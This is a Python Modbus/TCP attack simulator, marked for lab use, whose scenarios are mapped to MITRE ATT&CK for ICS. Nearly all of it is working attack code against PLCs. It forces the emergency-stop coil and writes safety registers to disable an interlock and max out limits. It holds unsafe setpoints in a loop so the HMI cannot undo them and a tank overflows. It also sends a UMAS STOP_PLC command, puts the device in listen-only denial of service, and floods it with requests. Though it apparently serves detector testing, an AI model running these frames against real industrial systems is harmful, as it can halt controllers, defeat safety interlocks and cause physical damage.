#!/usr/bin/env python3
"""
attacker.py - simulates an adversary on the OT network (LAB USE ONLY).

Uses raw sockets on purpose: libraries like pymodbus refuse to build broken
frames, but real attackers (and fuzzers) send whatever bytes they like.

Each scenario maps to a real-world technique (MITRE ATT&CK for ICS):
  recon_read     T0861 Point & Tag Identification  - read all registers
  write_coil     T0855 Unauthorized Command Message - FC05 emergency stop
  write_crit_06  T0836 Modify Parameter             - FC06 to a safety register
  write_multi    T0836 Modify Parameter             - FC16 disable interlock
  write_coils    T0855                              - FC15 force coils
  diagnostics    T0814 Denial of Service (FC08 sub 4 = listen-only)
  device_id      T0888 Remote System Info Discovery - FC43/14
  server_id      T0888                              - FC17
  umas           T0858 Change Operating Mode        - FC90 (Schneider UMAS)
  unknown_fc     fuzzing                            - FC 0x30
  openplc_debug  T0845 Program Upload / T0836       - FC 0x41 OpenPLC debugger
  malformed      protocol abuse                     - bad PID / bad LEN
  flood          T0814 Denial of Service            - request burst
  overflow       T0831 Manipulation of Control      - hold unsafe values -> tank overflow
"""
import argparse
import socket
import struct
import sys
import time

sys.path.insert(0, __import__("os").path.dirname(__file__))
from modbus_common import build_adu, fc_name, EXCEPTION_CODES  # noqa: E402

TID = [0x1000]


def next_tid():
    TID[0] = (TID[0] + 1) & 0xFFFF
    return TID[0]


class Target:
    def __init__(self, host, port, src, unit):
        self.host, self.port, self.src, self.unit = host, port, src, unit

    def connect(self, timeout=2.0):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        if self.src:
            s.bind((self.src, 0))
        s.connect((self.host, self.port))
        return s

    def send(self, frame: bytes, label: str, expect_reply=True, timeout=2.0):
        try:
            s = self.connect(timeout)
        except OSError as e:
            print(f"  [!] connect failed: {e}")
            return None
        with s:
            s.sendall(frame)
            print(f"  -> {label:<45} {frame.hex(' ')}")
            if not expect_reply:
                time.sleep(0.3)
                return None
            try:
                resp = s.recv(260)
            except socket.timeout:
                print("  <- (no reply - timeout)")
                return None
        if not resp:
            print("  <- (connection closed by PLC)")
            return None
        fc = resp[7] if len(resp) > 7 else None
        if fc is not None and fc & 0x80:
            code = resp[8] if len(resp) > 8 else 0
            print(f"  <- EXCEPTION {code} {EXCEPTION_CODES.get(code, '?')} for {fc_name(fc & 0x7F)}")
        else:
            print(f"  <- reply {resp.hex(' ')}")
        return resp

    def req(self, fc, data=b"", **kw):
        return build_adu(fc, data, tid=next_tid(), uid=self.unit, **kw)


# --------------------------------------------------------------------------- scenarios
def recon_read(t, a):
    t.send(t.req(0x03, struct.pack(">HH", 0, 20)), "FC03 read HR0..19 (recon)")
    t.send(t.req(0x01, struct.pack(">HH", 0, 16)), "FC01 read coils 0..15 (recon)")


def write_coil(t, a):
    t.send(t.req(0x05, struct.pack(">HH", 2, 0xFF00)), "FC05 coil C2 emergency_stop=ON")
    t.send(t.req(0x05, struct.pack(">HH", 2, 0x0000)), "FC05 coil C2 emergency_stop=OFF")


def write_crit_06(t, a):
    # FC06 is whitelisted for the HMI - but only for HR1. Address policy catches this.
    t.send(t.req(0x06, struct.pack(">HH", 12, 0)), "FC06 HR12 interlock_enable=0")


def write_multi(t, a):
    vals = [65535, 100, 0]                      # trip limit, max speed, interlock
    data = struct.pack(">HHB", 10, len(vals), 2 * len(vals)) + struct.pack(">3H", *vals)
    t.send(t.req(0x10, data), "FC16 HR10..12 = 65535,100,0 (disable safety)")
    # also push the setpoint so the pump runs flat out -> overflow
    data = struct.pack(">HHB", 1, 1, 2) + struct.pack(">H", 1100)
    t.send(t.req(0x10, data), "FC16 HR1 setpoint=1100")


def overflow(t, a):
    """Persistent attack: keep re-writing the safety registers so the HMI can't undo it.
    Watch the PLC log: level climbs past 1000 -> state=OVERFLOW!"""
    data_safety = struct.pack(">HHB", 10, 3, 6) + struct.pack(">3H", 65535, 100, 0)
    data_sp = struct.pack(">HHB", 1, 1, 2) + struct.pack(">H", 1100)
    try:
        s = t.connect()
    except OSError as e:
        print(f"  [!] connect failed: {e}")
        return
    print(f"  -> holding HR10..12=65535,100,0 and HR1=1100 for {a.hold}s (FC16 every 0.5s)")
    with s:
        end = time.time() + a.hold
        while time.time() < end:
            for d in (data_safety, data_sp):
                s.sendall(t.req(0x10, d))
                s.recv(260)
            time.sleep(0.5)
    s2 = t.connect()
    with s2:
        s2.sendall(t.req(0x03, struct.pack(">HH", 0, 1)))
        level = struct.unpack(">H", s2.recv(260)[9:11])[0]
    print(f"  <- tank level is now {level} (overflow > 1000)")


def write_coils(t, a):
    t.send(t.req(0x0F, struct.pack(">HHB", 0, 3, 1) + bytes([0b011])), "FC15 coils C0..C2 = 1,1,0")


def diagnostics(t, a):
    sub = a.diag_sub
    label = "FC08 sub 0x%04X %s" % (sub, "(FORCE LISTEN ONLY)" if sub == 4 else "(echo)")
    t.send(t.req(0x08, struct.pack(">HH", sub, 0xA5A5)), label)


def device_id(t, a):
    t.send(t.req(0x2B, bytes([0x0E, 0x01, 0x00])), "FC43/14 Read Device Identification")


def server_id(t, a):
    t.send(t.req(0x11), "FC17 Report Server ID")


def umas(t, a):
    # 0x5A <session> <umas fc>; 0x02 = READ_ID, 0x40/0x41 = START/STOP PLC
    t.send(t.req(0x5A, bytes([0x00, 0x02])), "FC90 UMAS READ_ID")
    t.send(t.req(0x5A, bytes([0x00, 0x41])), "FC90 UMAS STOP_PLC (would halt a Schneider PLC)")


def unknown_fc(t, a):
    t.send(t.req(0x30, b"\xde\xad\xbe\xef"), "FC48 (undefined, fuzzing)")


def openplc_debug(t, a):
    # OpenPLC adds private FCs 0x41-0x45 for its editor's debugger. 0x42 can FORCE
    # variables. We only send 0x41 (read debug info) - still a red flag.
    t.send(t.req(0x41), "FC65 OpenPLC debug info")


def malformed(t, a):
    t.send(t.req(0x03, struct.pack(">HH", 0, 1), pid=0x1234), "bad protocol id 0x1234", timeout=1)
    t.send(t.req(0x03, struct.pack(">HH", 0, 1), length=200), "LEN=200 but only 6 bytes follow",
           timeout=1)
    t.send(t.req(0x03, b"", length=1), "LEN=1 (no function code)", timeout=1)


def flood(t, a):
    print(f"  -> flooding {a.flood_count} FC03 requests on one connection ...")
    try:
        s = t.connect()
    except OSError as e:
        print(f"  [!] connect failed: {e}")
        return
    with s:
        start = time.time()
        for _ in range(a.flood_count):
            s.sendall(t.req(0x03, struct.pack(">HH", 0, 10)))
            try:
                s.recv(260)
            except socket.timeout:
                break
        dt = time.time() - start
    print(f"  <- sent {a.flood_count} requests in {dt:.2f}s ({a.flood_count / dt:.0f} req/s)")


SCENARIOS = {f.__name__: f for f in (recon_read, write_coil, write_crit_06, write_multi, write_coils,
                                     diagnostics, device_id, server_id, umas, unknown_fc, openplc_debug,
                                     malformed, flood, overflow)}


def main():
    ap = argparse.ArgumentParser(description="Modbus/TCP attack simulator (lab use only)")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=502)
    ap.add_argument("--src", help="source IP to bind (e.g. 127.0.0.66 in local lab)")
    ap.add_argument("--unit", type=int, default=1)
    ap.add_argument("--diag-sub", type=lambda x: int(x, 0), default=0x0000,
                    help="FC08 sub-function (0x0004 = force listen only, breaks the PLC until restart)")
    ap.add_argument("--flood-count", type=int, default=300)
    ap.add_argument("--hold", type=float, default=12, help="seconds the overflow attack persists")
    ap.add_argument("--delay", type=float, default=1.0, help="pause between scenarios")
    ap.add_argument("scenarios", nargs="*", default=["all"],
                    help="any of: all " + " ".join(SCENARIOS))
    a = ap.parse_args()
    names = list(SCENARIOS) if "all" in a.scenarios else a.scenarios
    t = Target(a.host, a.port, a.src, a.unit)
    for n in names:
        if n not in SCENARIOS:
            sys.exit(f"unknown scenario {n}")
        print(f"\n[*] scenario: {n}")
        SCENARIOS[n](t, a)
        time.sleep(a.delay)


if __name__ == "__main__":
    main()
